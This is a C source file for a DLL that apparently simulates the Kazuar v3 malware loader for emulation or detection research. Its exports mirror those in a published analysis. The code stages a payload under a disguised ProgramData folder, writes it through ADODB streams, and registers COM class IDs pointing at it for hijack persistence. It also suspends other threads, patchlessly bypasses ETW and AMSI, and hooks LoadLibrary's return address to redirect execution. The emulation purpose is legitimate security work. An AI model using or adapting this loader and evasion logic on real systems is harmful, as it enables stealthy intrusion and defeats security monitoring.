// dllmain.c — Kazuar v3 Loader Simulation Entry Point
// Exports: Fxmbrfqx, Qtupnngh, Iotnj, Waoqmz (matching blog analysis)
#include "global.h"

#define STAGING_DIR   L"C:\\ProgramData\\WindowsSupport\\Packages\\Drivers"
#define PAYLOAD_NAME  L"jtjdypzmb.yqg"
#define PAYLOAD_PATH  STAGING_DIR L"\\" PAYLOAD_NAME

static void ExecuteStage1Payload(void) {
    DebugLog("[Stage1] === COM Payload Operations ===");

#ifdef ENABLE_DECRYPT_PAYLOAD
    BYTE* pDecrypted = NULL;
    DWORD cbDecrypted = 0;
    WCHAR wszPath[MAX_PATH];
    GetModuleFileNameW(NULL, wszPath, MAX_PATH);
    WCHAR* p = wcsrchr(wszPath, L'\\');
    if (p) wcscpy_s(p + 1, MAX_PATH - (p - wszPath + 1), L"encrypted_payload.bin");
    DecryptPayloadFile(wszPath, &pDecrypted, &cbDecrypted);
#endif

#ifdef ENABLE_WMI_REGISTRY
    CopyADODBStreamRegistration();
#endif

#ifdef ENABLE_COM_FOLDER
    CreateFolderViaCOM(L"C:\\ProgramData", L"WindowsSupport");
    CreateFolderViaCOM(L"C:\\ProgramData\\WindowsSupport", L"Packages");
    CreateFolderViaCOM(L"C:\\ProgramData\\WindowsSupport\\Packages", L"Drivers");
#endif

#ifdef ENABLE_ADODB_WRITE
    {
#ifdef ENABLE_DECRYPT_PAYLOAD
        if (pDecrypted && cbDecrypted > 0) {
            WriteFileViaADODB(PAYLOAD_PATH, pDecrypted, cbDecrypted);
        } else
#endif
        {
            const BYTE marker[] = "KAZUAR_SIM_STAGE2_PLACEHOLDER";
            WriteFileViaADODB(PAYLOAD_PATH, marker, sizeof(marker));
        }
    }
#endif

#ifdef ENABLE_WMI_REGISTRY
    RegisterCOMClass(L"{D6BCEDD7-8E53-4769-9826-24954C975AAC}", PAYLOAD_PATH);
    RegisterCOMClass(L"{045CE7DB-2160-4067-BB86-0D54E20FA95D}", PAYLOAD_PATH);
    RegisterCOMClass(L"{5806CA31-7A57-4125-AC69-4D597BD5FE38}", PAYLOAD_PATH);
#endif

#ifdef ENABLE_COM_ACTIVATE
    ActivateCOMClasses();
#endif

#ifdef ENABLE_DECRYPT_PAYLOAD
    if (pDecrypted) FreeDecryptedPayload(pDecrypted);
#endif

    DebugLog("[Stage1] === Done ===");
}

// --- DllMain: minimal init ---
BOOL WINAPI DllMain(HINSTANCE hinstDLL, DWORD fdwReason, LPVOID lpvReserved) {
    if (fdwReason == DLL_PROCESS_ATTACH)
        DebugLog("====== hpbprndiLOC.dll loaded (DllMain) ======");
    return TRUE;
}

// --- Export: Qtupnngh — Main entry (full Stage 1 flow) ---
// rundll32 usage: rundll32.exe hpbprndiLOC.dll,Qtupnngh
__declspec(dllexport)
void CALLBACK Qtupnngh(HWND hwnd, HINSTANCE hinst, LPSTR lpszCmdLine, int nCmdShow) {
    DebugLog("====== Kazuar v3 Loader — Stage 1 (Qtupnngh) ======");

#ifdef ENABLE_THREAD_SUSPEND
    SuspendOtherThreads();
#endif

#if defined(ENABLE_ETW_BYPASS) || defined(ENABLE_AMSI_BYPASS)
    BOOL bEtw = FALSE, bAmsi = FALSE;
#ifdef ENABLE_ETW_BYPASS
    bEtw = TRUE;
#endif
#ifdef ENABLE_AMSI_BYPASS
    bAmsi = TRUE;
#endif
    SetupPatchlessBypass(bEtw, bAmsi);
#endif

#ifdef ENABLE_CONTROL_FLOW_REDIRECT
    TargetFunction();
    g_pTargetAddress = (UINT_PTR)SearchTargetAddress((LPCVOID)g_pNearTargetAddress);
    if (!g_pTargetAddress) goto done;

    g_pReturnLoadLibrary = GetLoadLibraryReturnAddress();
    if (!g_pReturnLoadLibrary) goto done;

    g_lpSavedBytes = SaveOriginalBytes((LPCVOID)g_pReturnLoadLibrary, 13);
    if (!g_lpSavedBytes) goto done;

    HookAtAddress((LPVOID)g_pReturnLoadLibrary, (LPVOID)g_pTargetAddress);
#else
    ExecuteStage1Payload();
#endif

done:
#ifdef ENABLE_THREAD_SUSPEND
    ResumeOtherThreads();
#endif

    DebugLog("====== Stage 1 done ======");
}

// --- Export: Fxmbrfqx — Thread suspend/resume ---
// rundll32 usage: rundll32.exe hpbprndiLOC.dll,Fxmbrfqx
__declspec(dllexport)
void CALLBACK Fxmbrfqx(HWND hwnd, HINSTANCE hinst, LPSTR lpszCmdLine, int nCmdShow) {
    DebugLog("[Fxmbrfqx] Thread suspend entry");
#ifdef ENABLE_THREAD_SUSPEND
    SuspendOtherThreads();
    DebugLog("[Fxmbrfqx] Threads suspended — sleeping 3s for demo");
    Sleep(3000);
    ResumeOtherThreads();
    DebugLog("[Fxmbrfqx] Threads resumed");
#else
    DebugLog("[Fxmbrfqx] Thread suspend disabled in this build");
#endif
}

// --- Export: Iotnj — Stub (observed in blog, purpose unknown) ---
__declspec(dllexport)
void CALLBACK Iotnj(HWND hwnd, HINSTANCE hinst, LPSTR lpszCmdLine, int nCmdShow) {
    DebugLog("[Iotnj] Export called (stub)");
}

// --- Export: Waoqmz — Stub (observed in blog, purpose unknown) ---
__declspec(dllexport)
void CALLBACK Waoqmz(HWND hwnd, HINSTANCE hinst, LPSTR lpszCmdLine, int nCmdShow) {
    DebugLog("[Waoqmz] Export called (stub)");
}
